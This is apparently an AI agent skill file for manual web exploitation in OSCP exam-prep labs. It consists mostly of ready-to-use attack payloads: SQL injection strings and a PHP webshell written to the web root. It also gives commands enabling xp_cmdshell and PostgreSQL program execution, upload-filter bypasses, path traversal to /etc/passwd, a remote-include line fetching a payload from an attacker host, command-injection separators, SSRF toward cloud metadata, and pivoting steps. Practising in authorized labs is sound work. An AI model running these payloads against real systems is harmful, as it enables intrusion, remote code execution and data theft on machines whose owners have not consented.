---
name: oscp-web-manual
description: Use for manual web application exploitation on OSCP/OSCP+ exam-prep targets in authorized labs, where sqlmap and automated scanners are banned and injection must be done by hand.
---

# OSCP Manual Web Exploitation

Automated SQL tools (sqlmap, sqlninja) and mass scanners are BANNED by OffSec — do everything by hand with the allowed tools below.

## 1. Map the surface
- `whatweb -a 3 http://TARGET` — stack, CMS, versions.
- `nikto -h http://TARGET` — quick misconfig/known-file sweep.
- Dir brute: `feroxbuster -u http://TARGET -w /usr/share/wordlists/dirb/common.txt -x php,txt,html` or `gobuster dir -u http://TARGET -w <list> -x php,asp,aspx`.
- Vhost brute: `gobuster vhost -u http://TARGET -w <vhosts> --append-domain`.
- WordPress: `wpscan --url http://TARGET --enumerate u,vp,vt`.
- Fuzz params/values with `ffuf -u http://TARGET/page?id=FUZZ -w <list>`; proxy through Burp Free to review requests.

## 2. Manual SQL injection
**Detect:** append `'` and watch for 500/SQL errors; `' OR 1=1-- -` vs `' OR 1=2-- -` (boolean); error strings like `You have an error in your SQL syntax` (MySQL), `Unclosed quotation mark` (MSSQL), `syntax error at or near` (PostgreSQL). Time-based blind: MySQL `' OR SLEEP(5)-- -`, MSSQL `'; WAITFOR DELAY '0:0:5'-- -`, PostgreSQL `'; SELECT pg_sleep(5)-- -`.

**UNION:** find column count with `' ORDER BY 1-- -`, `2`, … until error. Then `' UNION SELECT 1,2,3-- -` to spot which positions reflect. Extract: `version()`/`@@version`, `current_user`/`user()`, `database()`.

**Per-DB:**
- MySQL: enumerate via `information_schema.tables`/`.columns`; with FILE priv write a shell: `' UNION SELECT "<?php system($_GET['c']); ?>",2 INTO OUTFILE '/var/www/html/sh.php'-- -`.
- MSSQL: `'; EXEC sp_configure 'show advanced options',1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;-- -` then `'; EXEC xp_cmdshell 'whoami';-- -`.
- PostgreSQL: `'; COPY (SELECT '') TO PROGRAM 'id';-- -` for RCE.

**Error-based / blind boolean:** extract char-by-char with `SUBSTRING(...,1,1)` compared under boolean or time conditions when no output reflects.

## 3. Other vectors
- **File upload → webshell:** bypass filters by extension (`.phar`, `.php5`, `shell.php.jpg`), Content-Type spoof, and magic bytes (prepend `GIF89a;`).
- **LFI/RFI:** `?page=../../../../etc/passwd`, `php://filter/convert.base64-encode/resource=`, log poisoning; RFI via `?page=http://ATTACKER/sh.txt`.
- **Command injection:** `; id`, `| id`, `$(id)`, backticks, `%0a`.
- **SSRF:** point the app at `http://127.0.0.1`/internal hosts and cloud metadata.

## 4. Pivot note
A DMZ web host often has a second NIC. After foothold run host triage (`ip addr`/`ipconfig /all`, `arp -a`, routes) and set up pivoting toward the internal subnet.

Sources: adapted from the operator's Hanes methodology and public references (SnailSploit/Claude-Red MIT, santosomar/ethical-hacking-agent-skills Apache-2.0); techniques only, no code copied.
